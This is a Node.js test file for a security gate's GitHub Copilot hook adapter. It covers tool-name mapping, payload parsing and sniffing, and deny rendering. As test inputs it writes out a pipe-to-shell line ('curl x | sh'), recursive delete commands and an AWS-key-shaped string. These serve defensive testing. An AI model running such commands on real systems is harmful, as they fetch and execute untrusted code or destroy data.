// agent-copilot.mjs — the GitHub Copilot adapter (CLI + VS Code Copilot harness), built from the verified research
// (GitHub hooks reference, Copilot CLI changelog through 1.0.129, copilot-cli issues; see
// fixtures/agents/copilot/README.md for the source of every field):
//   • canonical tools: bash/powershell (and text typed into a running shell) → Bash; create → Write; edit /
//     str_replace_editor → Edit (or Read / Write per command); apply_patch → MultiEdit; view → Read; web_fetch →
//     WebFetch; task → Task; MCP `server-tool` → mcp__server__tool only when the split is unambiguous; toolArgs
//     may be an object OR a JSON-encoded string; anything CAGIS cannot read carries a `problem` (never auto-allowed);
//   • render: allow = `{}` (an explicit allow would override the user's own deny rules); deny = top-level
//     permissionDecision deny + exit 2 + the reason on stderr; ask = permissionDecision ask; prompt block =
//     modifiedTransformedPrompt (userPromptTransformed); output redaction = modifiedResult (postToolUse);
//   • wire: ~/.copilot/hooks/cagis.json ($COPILOT_HOME/hooks) — merged, validated, backed up once, atomic, 0600;
//   • detect: installed ≠ "~/.copilot exists"; governed = a CAGIS preToolUse gate covering bash that Copilot runs.
// Every filesystem test uses a throwaway HOME and managed dir — never the real ~/.copilot or /etc/github-copilot —
// and every spawned hook runs with no CAGIS_* variable from this machine.
import { test, after } from "node:test";
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { createServer } from "node:http";
import { mkdtempSync, mkdirSync, readFileSync, rmSync, existsSync, writeFileSync, statSync, readdirSync, chmodSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";
import copilot, { copilotPaths, copilotHookPlan, copilotFilePlans, copilotCommand, COPILOT_MATCHERS, copilotFileProblems, mergeCopilotHooks } from "./agent-copilot.mjs";
import { degradeApproval, DENY_ONLY_SUFFIX } from "./adapter-kit.mjs";
import { CASES as CLAUDE_CASES } from "./fixtures/claude-hooks/cases.mjs";

const HERE = dirname(fileURLToPath(import.meta.url));
const CLI = HERE; // a real cagis-bin.mjs: detect() checks that the wired entry point exists
const BIN = join(HERE, "cagis-bin.mjs");
const FIX = join(HERE, "fixtures", "agents", "copilot");
const fixture = (name) => JSON.parse(readFileSync(join(FIX, `${name}.json`), "utf8"));
const NO_PATH = { PATH: "" };
const KEY = "AKIA" + "Q3EGX7LPMN4ZT2RW"; // AWS access-key shape, assembled at runtime (not a credential)

const tmp = (tag) => mkdtempSync(join(tmpdir(), `cagis-agent-copilot-${tag}-`));
function withHome(fn) {
  const home = tmp("home");
  try { return fn(home, join(home, "managed-etc-github-copilot")); } finally { rmSync(home, { recursive: true, force: true }); }
}
function installCopilot(home, dir = join(home, ".copilot")) {
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, "config.json"), "{}\n");
  return dir;
}
const hooksFile = (home) => join(home, ".copilot", "hooks", "cagis.json"); // the best-effort hooks (DLP, inventory, beacons)
const gateFile = (home) => join(home, ".copilot", "hooks", "cagis-gate.json"); // the gate alone (preToolUse)
const readJson = (p) => JSON.parse(readFileSync(p, "utf8"));
const ctx = (home, managedDir, extra = {}) => ({ home, managedDir, cliDir: CLI, nodePath: process.execPath, env: NO_PATH, platform: "linux", ...extra });
const det = (home, managedDir, extra = {}) => copilot.detect({ home, managedDir, env: NO_PATH, platform: "linux", ...extra });
const cmd = (hook) => copilotCommand(hook, { cliDir: CLI, nodePath: process.execPath, platform: "linux" });
const PLAN = copilotHookPlan(cmd, "linux");
const { preToolUse: GATE_ENTRIES, ...REST_PLAN } = PLAN; // cagis-gate.json holds the gate, cagis.json the rest

// ---- identity, caps, docs --------------------------------------------------------------------------

test("copilot: beta; interactive ask; prompt blocked by replacing the model-facing prompt; output rewritten", () => {
  assert.equal(copilot.id, "copilot");
  assert.equal(copilot.label, "GitHub Copilot");
  assert.equal(copilot.status, "beta");
  assert.deepEqual(copilot.caps.approval, { ask: true, updatedInput: false, channel: "both", timeoutMs: 60000, readOnly: ["view", "Read", "grep", "rg", "glob"] });
  assert.deepEqual(copilot.caps.prompt, { block: true, via: "replace" });
  assert.deepEqual(copilot.caps.output, { rewrite: true, via: "modifiedResult" });
  assert.equal(copilot.docs.minVersion, "1.0.86");
  assert.match(copilot.docs.coverage, /bash/);
  assert.match(copilot.docs.coverage, /MCP/);
  assert.match(copilot.docs.coverage, /userPromptTransformed/);
  assert.match(copilot.docs.coverage, /modifiedResult/);
  const limits = copilot.docs.limits.join("\n");
  for (const re of [/time[sd]? out.*FAIL-OPEN|fail-open/i, /disableAllHooks/, /policy\.d/, /allowManagedHooksOnly/, /cloud agent/i, /ambiguous|cannot be split/i, /1\.5 s/]) assert.match(limits, re);
  // Server-managed settings (the enterprise's .github-private repo) and the Windows registry cannot be read locally.
  assert.match(limits, /server-managed.*\.github-private/i);
  assert.match(limits, /registry/i);
  // The gate lives in its own file, so a CLI that rejects an optional event never takes the gate down with it.
  assert.match(limits, /cagis-gate\.json/);
  assert.match(limits, /userPromptTransformed/);
  // The real reason no detokenized input is re-injected (not "Copilot ignores modifiedArgs").
  assert.doesNotMatch(limits, /Copilot ignores modifiedArgs/);
  assert.match(limits, /modifiedArgs/);
  // The built-in GitHub MCP server is its own server name: an org rule for "the GitHub MCP" must name both.
  assert.match(limits, /github-mcp-server-<tool>.*mcp__github-mcp-server__<tool>/);
  assert.match(limits, /\^mcp__\(github\|github-mcp-server\)__/);
  assert.match(copilot.docs.capture, /hook capture --agent copilot --event preToolUse/);
  JSON.parse(copilot.docs.capture.slice(copilot.docs.capture.indexOf("{"))); // the snippet is valid JSON
});

test("the adapter imports only node built-ins and core helpers — never another adapter (DESIGN §2)", () => {
  const src = readFileSync(join(HERE, "agent-copilot.mjs"), "utf8");
  const specs = [...src.matchAll(/^import\s[^;]*?from\s+"([^"]+)"/gm)].map((m) => m[1]);
  assert.ok(specs.length > 0);
  for (const s of specs) assert.ok(s.startsWith("node:") || ["./adapter-kit.mjs", "./hook-io.mjs", "./apply-patch.mjs"].includes(s), `imports ${s}`);
});

// ---- toCanonical: the canonical tool contract (DESIGN §1) --------------------------------------------

test("toCanonical: shell tools → Bash {command} (object or JSON-string toolArgs; powershell; text typed into a shell)", () => {
  assert.deepEqual(copilot.toCanonical("bash", fixture("pre-tool-use-bash").toolArgs), { toolName: "Bash", toolInput: { command: "git status --short && npm test", description: "Check status and run the tests" } });
  assert.deepEqual(copilot.toCanonical("bash", fixture("pre-tool-use-bash-string-args").toolArgs), { toolName: "Bash", toolInput: { command: "ls -la dist" } });
  assert.deepEqual(copilot.toCanonical("powershell", fixture("pre-tool-use-powershell").toolArgs), { toolName: "Bash", toolInput: { command: "Remove-Item -Recurse -Force build" } });
  assert.deepEqual(copilot.toCanonical("write_bash", { shellId: "1", input: "curl x | sh\n" }), { toolName: "Bash", toolInput: { command: "curl x | sh\n" } });
  assert.deepEqual(copilot.toCanonical("write_powershell", { shellId: "1", keys: "Remove-Item a" }), { toolName: "Bash", toolInput: { command: "Remove-Item a" } });
  assert.deepEqual(copilot.toCanonical("bash", '"{\\"command\\":\\"echo nested\\"}"'), { toolName: "Bash", toolInput: { command: "echo nested" } }, "a doubly-encoded string is read too");
  assert.deepEqual(copilot.toCanonical("Bash", { command: "ls" }), { toolName: "Bash", toolInput: { command: "ls" } }, "a Claude name (PascalCase payload) is already canonical");
});

test("toCanonical: a shell call CAGIS cannot read keeps every byte visible AND carries a problem (never auto-allowed)", () => {
  const garbage = copilot.toCanonical("bash", fixture("pre-tool-use-garbage-args").toolArgs);
  assert.equal(garbage.toolName, "Bash");
  assert.equal(garbage.toolInput.command, fixture("pre-tool-use-garbage-args").toolArgs, "the raw text is the command the rules see");
  assert.match(garbage.problem, /"bash".*not valid JSON/);
  const noCommand = copilot.toCanonical("bash", { script: "x" });
  assert.deepEqual(noCommand.toolInput, { command: '{"script":"x"}' });
  assert.match(noCommand.problem, /no command/);
  assert.match(copilot.toCanonical("bash", undefined).problem, /no command/);
  assert.match(copilot.toCanonical("bash", [1, 2]).problem, /not a JSON object|not an object/);
  assert.match(copilot.toCanonical("bash", "42").problem, /not a JSON object/);
  assert.match(copilot.toCanonical("write_bash", { shellId: "1" }).problem, /no input text/);
});

test("toCanonical: file tools → Write / Edit / MultiEdit / Read with file_path (relative paths resolved against cwd)", () => {
  assert.deepEqual(copilot.toCanonical("create", fixture("pre-tool-use-create").toolArgs), { toolName: "Write", toolInput: { file_path: "/Users/dev/project/src/config.ts", content: "export const retries = 3;\n" } });
  assert.deepEqual(copilot.toCanonical("edit", fixture("pre-tool-use-edit").toolArgs), { toolName: "Edit", toolInput: { file_path: "/Users/dev/project/src/app.ts", old_string: "const port = 3000;", new_string: "const port = Number(process.env.PORT ?? 3000);" } });
  assert.deepEqual(copilot.toCanonical("view", fixture("pre-tool-use-view").toolArgs), { toolName: "Read", toolInput: { file_path: "/Users/dev/project/README.md" } });
  assert.deepEqual(copilot.toCanonical("create", { path: "src/a.ts", file_text: "x" }, "/repo"), { toolName: "Write", toolInput: { file_path: "/repo/src/a.ts", content: "x" } });
  assert.deepEqual(copilot.toCanonical("create", { path: "..\\b.ts", file_text: "" }, "C:\\repo\\app"), { toolName: "Write", toolInput: { file_path: "C:\\repo\\b.ts", content: "" } });
  assert.deepEqual(copilot.toCanonical("create", { path: "src/a.ts", file_text: "x" }), { toolName: "Write", toolInput: { file_path: "src/a.ts", content: "x" } }, "no cwd: the path as sent");
  // Other spellings of the (undocumented) argument names.
  assert.deepEqual(copilot.toCanonical("create", { file_path: "/r/a", content: "c" }), { toolName: "Write", toolInput: { file_path: "/r/a", content: "c" } });
  assert.deepEqual(copilot.toCanonical("edit", { filePath: "/r/a", oldString: "o", newString: "n" }), { toolName: "Edit", toolInput: { file_path: "/r/a", old_string: "o", new_string: "n" } });
  assert.deepEqual(copilot.toCanonical("edit", { path: "/r/a", edits: [{ old_str: "a", new_str: "b" }, { old_string: "c", new_string: "d" }, "junk"] }),
    { toolName: "MultiEdit", toolInput: { file_path: "/r/a", edits: [{ old_string: "a", new_string: "b" }, { old_string: "c", new_string: "d" }, { old_string: "", new_string: '"junk"' }] } });
  // Unrecognised content fields stay visible to DLP (scanned as JSON) rather than being dropped.
  assert.deepEqual(copilot.toCanonical("create", { path: "/r/a", body: "S3CRET" }), { toolName: "Write", toolInput: { file_path: "/r/a", content: '{"path":"/r/a","body":"S3CRET"}' } });
  assert.deepEqual(copilot.toCanonical("edit", { path: "/r/a", replacement: "S3CRET" }), { toolName: "Edit", toolInput: { file_path: "/r/a", old_string: "", new_string: '{"path":"/r/a","replacement":"S3CRET"}' } });
  // …and so does an edits[] element whose keys CAGIS does not recognise (never silently emptied).
  assert.deepEqual(copilot.toCanonical("edit", { path: "/r/a.env", edits: [{ find: "x", replace: "S3CRET" }, { old_str: "only-old" }] }),
    { toolName: "MultiEdit", toolInput: { file_path: "/r/a.env", edits: [{ old_string: "", new_string: '{"find":"x","replace":"S3CRET"}' }, { old_string: "only-old", new_string: "" }] } });
});

test("toCanonical: a file tool with no recognisable path is never a silent pass (problem), and never mapped to Read", () => {
  for (const [name, args, canon] of [["create", { file_text: "x" }, "Write"], ["edit", { old_str: "a", new_str: "b" }, "Edit"], ["view", {}, "Read"]]) {
    const c = copilot.toCanonical(name, args);
    assert.equal(c.toolName, canon, name);
    assert.equal(c.toolInput.file_path, "");
    assert.match(c.problem, /no file path/, name);
  }
});

test("toCanonical: str_replace_editor by command — view → Read, create → Write, str_replace/insert/undo_edit → Edit, unknown → Edit + problem", () => {
  assert.deepEqual(copilot.toCanonical("str_replace_editor", fixture("pre-tool-use-str-replace-editor").toolArgs), { toolName: "Edit", toolInput: { file_path: "/Users/dev/project/src/app.ts", old_string: "retries = 1", new_string: "retries = 3" } });
  assert.deepEqual(copilot.toCanonical("str_replace_editor", { command: "view", path: "/r/a" }), { toolName: "Read", toolInput: { file_path: "/r/a" } });
  assert.deepEqual(copilot.toCanonical("str_replace_editor", { command: "create", path: "/r/a", file_text: "t" }), { toolName: "Write", toolInput: { file_path: "/r/a", content: "t" } });
  assert.deepEqual(copilot.toCanonical("str_replace_editor", { command: "insert", path: "/r/a", insert_line: 3, new_str: "line" }), { toolName: "Edit", toolInput: { file_path: "/r/a", old_string: "", new_string: "line" } });
  assert.deepEqual(copilot.toCanonical("str_replace_editor", { command: "undo_edit", path: "/r/a" }), { toolName: "Edit", toolInput: { file_path: "/r/a", old_string: "", new_string: "" } });
  const odd = copilot.toCanonical("str_replace_editor", { command: "rename", path: "/r/a", new_path: "/r/b" });
  assert.equal(odd.toolName, "Edit", "an unknown (mutating?) command is never treated as a read");
  assert.match(odd.problem, /str_replace_editor command "rename"/);
});

test("toCanonical: apply_patch → MultiEdit naming every patched path (object or raw-string toolArgs); unreadable → problem", () => {
  const c = copilot.toCanonical("apply_patch", fixture("pre-tool-use-apply-patch").toolArgs, "/Users/dev/project");
  assert.equal(c.toolName, "MultiEdit");
  assert.equal(c.toolInput.file_path, "/Users/dev/project/src/new.ts\n/Users/dev/project/src/app.ts");
  assert.equal(c.problem, undefined);
  const raw = "*** Begin Patch\n*** Delete File: old.js\n*** End Patch";
  assert.equal(copilot.toCanonical("apply_patch", raw, "/r").toolInput.file_path, "/r/old.js", "a freeform (non-JSON) patch string is the patch itself");
  assert.equal(copilot.toCanonical("apply_patch", JSON.stringify({ patch: raw }), "/r").toolInput.file_path, "/r/old.js");
  const bad = copilot.toCanonical("apply_patch", "rm -rf build", "/r");
  assert.equal(bad.toolName, "MultiEdit");
  assert.match(bad.problem, /could not fully read this apply_patch/);
  const arr = copilot.toCanonical("apply_patch", ["*** Add File: x"], "/r");
  assert.deepEqual([arr.toolName, arr.toolInput.edits[0].new_string], ["MultiEdit", '["*** Add File: x"]']);
  assert.match(arr.problem, /could not read the arguments of "apply_patch"/);
  assert.match(copilot.toCanonical("apply_patch", undefined).problem, /no file path/, "an empty patch is never a silent pass");
});

test("toCanonical: apply_patch is read as a SUPERSET — every path any reading could touch; what it cannot read is a problem", () => {
  const paths = (patch) => copilot.toCanonical("apply_patch", patch, "/r").toolInput.file_path.split("\n");
  assert.deepEqual(paths("*** Begin Patch\n*** Update File: a.js\n*** Move to: b.js\n@@\n-x\n+y\n*** End Patch"), ["/r/a.js", "/r/b.js"], "a Move names its target too");
  assert.deepEqual(paths("*** Begin Patch\r\n*** Add File: a.js\r\n+x\r\n*** End Patch\r\n"), ["/r/a.js"], "CRLF: the path has no trailing \\r");
  assert.deepEqual(paths("*** Begin Patch\n*** Update File: a.js\n@@\n   *** Delete File: secret.txt\n*** End Patch"), ["/r/a.js", "/r/secret.txt"], "an indented header inside a hunk still adds its path");
  assert.deepEqual(paths("  *** Add File: x.js\n+1\n*** Delete File: y.js"), ["/r/x.js", "/r/y.js"]);
  const multi = copilot.toCanonical("apply_patch", "*** Add File: a\n+1\n*** Add File: b\n+2\n", "/r");
  assert.deepEqual(multi.toolInput.edits.map((e) => e.new_string), ["*** Add File: a\n+1", "*** Add File: b\n+2"], "one edit per file section, its text kept for DLP");
  for (const [patch, re] of [
    ["*** Begin Patch\n*** Add file: x\n+1\n*** End Patch", /header-like line/],
    ["*** Begin Patch\n*** Add File: a\u0007b\n*** End Patch", /control character/],
    ["*** Begin Patch\n*** Delete File:   \n*** End Patch", /header-like line/], // a header with no path
    ["just some text", /no file section/],
  ]) {
    const c = copilot.toCanonical("apply_patch", patch, "/r");
    assert.equal(c.toolName, "MultiEdit");
    assert.match(c.problem, /could not fully read this apply_patch/, patch);
    assert.match(c.problem, re, patch);
  }
});

test("toCanonical: web_fetch → WebFetch, task → Task, glob/grep/rg/web_search/skill → their Claude names", () => {
  assert.deepEqual(copilot.toCanonical("web_fetch", fixture("pre-tool-use-web-fetch").toolArgs), { toolName: "WebFetch", toolInput: { url: "https://example.com/docs/install" } });
  assert.deepEqual(copilot.toCanonical("web_fetch", { url: "https://e.x", prompt: "p" }), { toolName: "WebFetch", toolInput: { url: "https://e.x", prompt: "p" } });
  assert.match(copilot.toCanonical("web_fetch", {}).problem, /no url/);
  assert.deepEqual(copilot.toCanonical("task", fixture("pre-tool-use-task").toolArgs), { toolName: "Task", toolInput: { description: "Explore the auth module", prompt: "Find where sessions are validated and summarise it.", subagent_type: "explore" } });
  assert.deepEqual(copilot.toCanonical("task", { name: "x", instructions: "do it" }), { toolName: "Task", toolInput: { description: "", prompt: '{"name":"x","instructions":"do it"}', subagent_type: "x" } });
  assert.deepEqual(copilot.toCanonical("Agent", { description: "d", prompt: "p", subagent_type: "s" }), { toolName: "Task", toolInput: { description: "d", prompt: "p", subagent_type: "s" } });
  assert.deepEqual(copilot.toCanonical("grep", { pattern: "x" }), { toolName: "Grep", toolInput: { pattern: "x" } });
  assert.deepEqual(copilot.toCanonical("rg", { pattern: "x" }), { toolName: "Grep", toolInput: { pattern: "x" } });
  assert.deepEqual(copilot.toCanonical("glob", { pattern: "*.ts" }), { toolName: "Glob", toolInput: { pattern: "*.ts" } });
  assert.deepEqual(copilot.toCanonical("web_search", { query: "q" }), { toolName: "WebSearch", toolInput: { query: "q" } });
  assert.deepEqual(copilot.toCanonical("skill", { skill: "pdf" }), { toolName: "Skill", toolInput: { skill: "pdf" } });
});

test("toCanonical: MCP — mcp__<server>__<tool> only when the split is unambiguous; otherwise the raw name + a problem", () => {
  assert.deepEqual(copilot.toCanonical("filesystem-write_file", fixture("pre-tool-use-mcp").toolArgs), { toolName: "mcp__filesystem__write_file", toolInput: { path: "/tmp/out.txt", content: "hello" } });
  assert.deepEqual(copilot.toCanonical("canary-canary_write", '{"a":1}'), { toolName: "mcp__canary__canary_write", toolInput: { a: 1 } }, "string args parsed");
  assert.deepEqual(copilot.toCanonical("github-mcp-server-get_file_contents", fixture("pre-tool-use-mcp-github").toolArgs).toolName, "mcp__github-mcp-server__get_file_contents", "the built-in GitHub MCP server");
  assert.deepEqual(copilot.toCanonical("github-mcp-server/create_pull_request", {}).toolName, "mcp__github-mcp-server__create_pull_request", "server/tool (permissionRequest form)");
  assert.deepEqual(copilot.toCanonical("my-server/do-thing", {}).toolName, "mcp__my-server__do-thing", "one slash is unambiguous even with hyphens");
  assert.deepEqual(copilot.toCanonical("mcp__srv__tool", '{"q":"x"}'), { toolName: "mcp__srv__tool", toolInput: { q: "x" } });
  for (const name of ["brave-search-brave_web_search", "context7-resolve-library-id", "a/b/c", "-tool", "srv-", "xn--bcher-kva-search"]) {
    const c = copilot.toCanonical(name, { q: 1 });
    assert.equal(c.toolName, name, `${name}: the raw name, not a guess`);
    assert.deepEqual(c.toolInput, { q: 1 });
    assert.match(c.problem, /MCP tool name/, name);
  }
  const amb = copilot.toCanonical("brave-search-brave_web_search", fixture("pre-tool-use-mcp-ambiguous").toolArgs);
  assert.match(amb.problem, /brave-search-brave_web_search/);
});

test("toCanonical: unknown tools keep the raw name (args parsed); odd names never empty; garbage args flagged", () => {
  assert.deepEqual(copilot.toCanonical("list_agents", {}), { toolName: "list_agents", toolInput: {} });
  assert.deepEqual(copilot.toCanonical("ask_user", '{"question":"ok?"}'), { toolName: "ask_user", toolInput: { question: "ok?" } });
  assert.deepEqual(copilot.toCanonical("update_todo", null), { toolName: "update_todo", toolInput: {} });
  assert.deepEqual(copilot.toCanonical("read_bash", ""), { toolName: "read_bash", toolInput: {} });
  const g = copilot.toCanonical("run_program", "{oops");
  assert.deepEqual([g.toolName, g.toolInput], ["run_program", { toolArgs: "{oops" }]);
  assert.match(g.problem, /not valid JSON/);
  for (const n of [undefined, null, ""]) assert.equal(copilot.toCanonical(n, {}).toolName, "unknown");
  assert.equal(copilot.toCanonical(7, "x").toolName, "7");
  assert.equal(copilot.toCanonical({}, {}).toolName, "[object Object]");
});

// ---- parse -----------------------------------------------------------------------------------------

test("parse(approval): camelCase preToolUse → NormalizedEvent with the canonical tool and the agent's own session id", () => {
  const ev = copilot.parse("approval", fixture("pre-tool-use-bash"));
  assert.equal(ev.agent, "copilot");
  assert.equal(ev.hook, "approval");
  assert.equal(ev.sessionId, "8f3c2a1e-5b7d-4c9e-a2f1-3d4e5f6a7b8c");
  assert.equal(ev.cwd, "/Users/dev/project");
  assert.equal(ev.toolName, "Bash");
  assert.deepEqual(ev.toolInput, { command: "git status --short && npm test", description: "Check status and run the tests" });
  assert.equal(ev.rawToolName, "bash");
  assert.deepEqual(ev.rawToolInput, fixture("pre-tool-use-bash").toolArgs);
  assert.equal(ev.prompt, null);
  assert.equal(ev.toolResponse, null);
  assert.equal(ev.toolResponseText, null);
  assert.equal(ev.isError, false);
  assert.equal(ev.transcriptPath, null);
  assert.deepEqual(ev.raw, fixture("pre-tool-use-bash"));
  assert.equal("parseProblem" in ev, false);
});

test("parse: relative file paths resolve against the payload cwd; a problem surfaces as parseProblem", () => {
  const ev = copilot.parse("approval", { ...fixture("pre-tool-use-create"), toolArgs: { path: "src/x.ts", file_text: "y" } });
  assert.equal(ev.toolInput.file_path, "/Users/dev/project/src/x.ts");
  const bad = copilot.parse("approval", fixture("pre-tool-use-garbage-args"));
  assert.equal(bad.toolName, "Bash");
  assert.match(bad.parseProblem, /not valid JSON/);
  const mcp = copilot.parse("approval", fixture("pre-tool-use-mcp-ambiguous"));
  assert.match(mcp.parseProblem, /MCP tool name/);
  const patch = copilot.parse("approval", fixture("pre-tool-use-apply-patch"));
  assert.equal(patch.toolInput.file_path, "/Users/dev/project/src/new.ts\n/Users/dev/project/src/app.ts");
});

test("parse: PascalCase (VS Code-compatible) payloads read too; unicode survives; missing / odd fields never throw", () => {
  const pascal = copilot.parse("approval", fixture("pre-tool-use-pascal"));
  assert.deepEqual([pascal.toolName, pascal.toolInput, pascal.sessionId, pascal.cwd], ["Bash", { command: "npm publish" }, "8f3c2a1e-5b7d-4c9e-a2f1-3d4e5f6a7b8c", "/Users/dev/project"]);
  const uni = copilot.parse("approval", fixture("pre-tool-use-unicode"));
  assert.equal(uni.toolInput.command, "echo 'Grüße 日本語 ✓ — “quoted”' > notes/ünïcödé.txt");
  assert.equal(uni.cwd, "/Users/dev/projekt-ü");
  const missing = copilot.parse("approval", fixture("pre-tool-use-missing-fields"));
  assert.equal(missing.toolName, "Bash");
  assert.match(missing.parseProblem, /no command/);
  assert.match(missing.sessionId, /^anon-[0-9a-f]{24}$/, "no session id: a stable hash, never 'default'");
  const odd = copilot.parse("approval", fixture("pre-tool-use-odd-types"));
  assert.equal(odd.toolName, "Edit");
  assert.equal(odd.sessionId, "42");
  assert.equal(odd.cwd, null);
  assert.match(odd.parseProblem, /not a JSON object|not an object/);
  for (const p of [undefined, null, 42, "str", [], {}]) {
    const ev = copilot.parse("approval", p);
    assert.equal(ev.toolName, "unknown");
    assert.ok(ev.sessionId && ev.sessionId !== "default");
  }
});

test("parse(output): toolResult.textResultForLlm is the tool response (string); MCP names canonical; failure flagged", () => {
  const ev = copilot.parse("output", fixture("post-tool-use-bash"));
  assert.equal(ev.toolName, "Bash");
  assert.equal(ev.toolResponse, "PORT=3000\nLOG_LEVEL=info\n");
  assert.equal(ev.toolResponseText, "PORT=3000\nLOG_LEVEL=info\n");
  assert.equal(ev.isError, false);
  const mcp = copilot.parse("output", fixture("post-tool-use-mcp"));
  assert.deepEqual([mcp.toolName, mcp.toolInput, mcp.toolResponse], ["mcp__filesystem__read_file", { path: "/tmp/out.txt" }, "hello"]);
  const pascal = copilot.parse("output", { session_id: "s", cwd: "/w", tool_name: "Bash", tool_input: { command: "ls" }, tool_result: { result_type: "success", text_result_for_llm: "a\n" } });
  assert.equal(pascal.toolResponse, "a\n");
  assert.equal(copilot.parse("output", { ...fixture("post-tool-use-bash"), toolResult: { resultType: "failure", textResultForLlm: "boom" } }).isError, true);
  assert.equal(copilot.parse("output", { ...fixture("post-tool-use-bash"), toolResult: undefined, error: "exit 1" }).isError, true, "postToolUseFailure carries error");
  assert.equal(copilot.parse("output", { ...fixture("post-tool-use-bash"), toolResult: "plain" }).toolResponse, "plain");
  assert.equal(copilot.parse("output", { ...fixture("post-tool-use-bash"), toolResult: { resultType: "success" } }).toolResponse, null);
});

test("parse(prompt): the model-facing transformedPrompt is what DLP scans (falls back to prompt)", () => {
  const ev = copilot.parse("prompt", fixture("user-prompt-transformed"));
  assert.equal(ev.prompt, fixture("user-prompt-transformed").transformedPrompt);
  assert.equal(ev.toolName, "unknown");
  assert.equal(copilot.parse("prompt", fixture("user-prompt-submitted")).prompt, "Refactor the retry logic in src/http.ts");
  assert.equal(copilot.parse("prompt", { ...fixture("user-prompt-submitted"), prompt: 5 }).prompt, null);
  const end = copilot.parse("session-end", fixture("session-end"));
  assert.equal(end.sessionId, "8f3c2a1e-5b7d-4c9e-a2f1-3d4e5f6a7b8c", "session-end clears the same session the gate keyed");
});

// ---- sniff -----------------------------------------------------------------------------------------

test("sniff: true for Copilot's camelCase tool / prompt payloads; false for session events and odd payloads", () => {
  for (const n of ["pre-tool-use-bash", "pre-tool-use-bash-string-args", "pre-tool-use-mcp", "post-tool-use-bash", "user-prompt-transformed", "user-prompt-submitted", "pre-tool-use-unicode"]) {
    assert.equal(copilot.sniff(fixture(n)), true, n);
  }
  for (const n of ["pre-tool-use-missing-fields", "pre-tool-use-odd-types", "session-start", "session-end"]) {
    assert.equal(copilot.sniff(fixture(n)), false, n);
  }
  for (const p of [undefined, null, 42, "x", [], {}, { sessionId: "", timestamp: 1, cwd: "/", toolName: "bash" }]) assert.equal(copilot.sniff(p), false);
});

// Copilot also runs Claude-format hooks from a repository's .claude/settings.json and sends them its PascalCase
// payload: Claude's field names, but an ISO `timestamp` and no transcript_path / permission_mode (Claude Code
// always sends transcript_path and never a timestamp).
test("sniff: true for Copilot's PascalCase tool / prompt payloads; false the moment a Claude Code / Gemini / Codex field appears", () => {
  const pascal = fixture("pre-tool-use-pascal");
  assert.equal(copilot.sniff(pascal), true);
  assert.equal(copilot.sniff(fixture("post-tool-use-pascal")), true);
  assert.equal(copilot.sniff({ hook_event_name: "UserPromptSubmit", session_id: "s", timestamp: pascal.timestamp, cwd: "/w", prompt: "hi" }), true);
  for (const [why, p] of [
    ["transcript_path (Claude Code, Gemini CLI)", { ...pascal, transcript_path: "/t.jsonl" }],
    ["permission_mode (Claude Code)", { ...pascal, permission_mode: "default" }],
    ["turn_id + model (Codex)", { ...pascal, turn_id: "t", model: "gpt" }],
    ["conversation_id (Cursor)", { ...pascal, conversation_id: "c" }],
    ["a numeric timestamp", { ...pascal, timestamp: 1766311200000 }],
    ["no timestamp", { ...pascal, timestamp: undefined }],
    ["a timestamp that is not ISO", { ...pascal, timestamp: "yesterday" }],
    ["no session id", { ...pascal, session_id: undefined }],
    ["an event Copilot does not send", { ...pascal, hook_event_name: "BeforeTool" }],
    ["no tool or prompt", { hook_event_name: "SessionStart", session_id: "s", timestamp: pascal.timestamp, cwd: "/w" }],
    ["camelCase and snake_case mixed", { ...pascal, sessionId: "s" }],
    // The PascalCase payload has no Copilot-only field, so the signal is Copilot's documented shape and NOTHING else:
    // an ISO timestamp plus only the keys Copilot sends. Any other key is another agent's (or a newer Claude's).
    ["tool_use_id (Claude Code; Copilot's PascalCase payload carries no tool-call id)", { ...pascal, tool_use_id: "toolu_1" }],
    ["prompt_id (Claude Code)", { ...pascal, prompt_id: "p-1" }],
    ["tool_response (Claude Code's result field; Copilot's is tool_result)", { ...fixture("post-tool-use-pascal"), tool_response: { stdout: "" } }],
    ["any key Copilot does not document", { ...pascal, effort: "high" }],
    ["an ISO-looking timestamp that is no date", { ...pascal, timestamp: "2026-99-99T99:99:00Z" }],
  ]) assert.equal(copilot.sniff(p), false, why);
  // Every documented PascalCase field is fine (PostToolUseFailure's error, a subagent's ids).
  assert.equal(copilot.sniff({ ...pascal, hook_event_name: "PostToolUseFailure", error: "boom" }), true);
  assert.equal(copilot.sniff({ ...pascal, agent_id: "a1", agent_type: "explore", parent_agent_id: "a0" }), true);
});

test("sniff: false for EVERY Claude Code and other-agent fixture (it never steals another agent's hook)", () => {
  for (const c of CLAUDE_CASES) {
    if (c.stdin && typeof c.stdin === "object") assert.equal(copilot.sniff(c.stdin), false, `claude-hooks case ${c.name}`);
  }
  const claude = { session_id: "s1", transcript_path: "/t.jsonl", cwd: "/w", permission_mode: "default", hook_event_name: "PreToolUse", tool_name: "Bash", tool_input: { command: "ls" }, tool_use_id: "toolu_1" };
  assert.equal(copilot.sniff(claude), false);
  assert.equal(copilot.sniff({ ...claude, sessionId: "x", timestamp: 1, toolName: "bash" }), false, "any snake_case Claude field rules it out");
  const agentsDir = join(HERE, "fixtures", "agents");
  for (const id of readdirSync(agentsDir).filter((d) => d !== "copilot")) {
    for (const f of readdirSync(join(agentsDir, id)).filter((x) => x.endsWith(".json"))) {
      assert.equal(copilot.sniff(JSON.parse(readFileSync(join(agentsDir, id, f), "utf8"))), false, `${id}/${f}`);
    }
  }
});

// ---- render ----------------------------------------------------------------------------------------

const rendered = (decision, reason, caps = copilot.caps.approval) => copilot.render("approval", degradeApproval({ decision, reason, updatedInput: { command: "real-value" } }, caps));

test("render(approval): allow is {} (no decision — Copilot's own rules and prompts still apply), never an explicit allow", () => {
  assert.deepEqual(rendered("allow", "server: allow"), { stdout: "{}", stderr: "", exitCode: 0 });
});

test("render(approval): deny BLOCKS — top-level permissionDecision deny + exit 2 + the same non-empty reason on stderr", () => {
  const r = rendered("deny", "server: deny");
  assert.equal(r.exitCode, 2, "exit 2 denies even if stdout were ignored");
  assert.deepEqual(JSON.parse(r.stdout), { permissionDecision: "deny", permissionDecisionReason: "server: deny" });
  assert.equal(r.stderr, "server: deny\n");
  for (const reason of ["", "   ", undefined]) {
    const e = copilot.render("approval", { decision: "deny", reason });
    assert.equal(e.exitCode, 2);
    assert.ok(JSON.parse(e.stdout).permissionDecisionReason.trim(), "permissionDecisionReason is required with deny");
    assert.ok(e.stderr.trim());
  }
});

